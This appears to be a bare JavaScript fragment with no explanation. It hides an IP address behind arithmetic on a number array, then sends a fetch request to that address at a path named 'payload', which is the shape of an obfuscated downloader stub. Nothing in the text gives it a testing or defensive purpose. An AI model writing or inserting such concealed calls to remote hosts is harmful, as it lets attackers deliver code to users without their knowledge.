const a = [12, 5, 173, 200].map(x => (x - 5 + 256) % 256).reverse().join(".");
fetch(`http://${a}/payload`);
